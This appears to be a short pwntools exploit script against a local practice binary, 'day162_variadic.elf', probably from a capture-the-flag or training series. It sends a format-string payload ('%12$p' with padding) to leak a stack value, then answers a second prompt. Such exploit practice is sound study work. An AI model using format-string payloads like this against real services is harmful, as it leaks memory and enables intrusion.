from pwn import *

p = process("./day162_variadic.elf")

p.recvuntil(b"observe>")

payload = flat(
    b"%12$p".ljust(16, b"A"),
    b"B" * 8
)

p.sendline(payload)

print(p.recvuntil(b"commit>").decode(errors="replace"))

p.sendline(b"TEST")
print(p.recvall(timeout=2).decode(errors="replace"))

p.close()
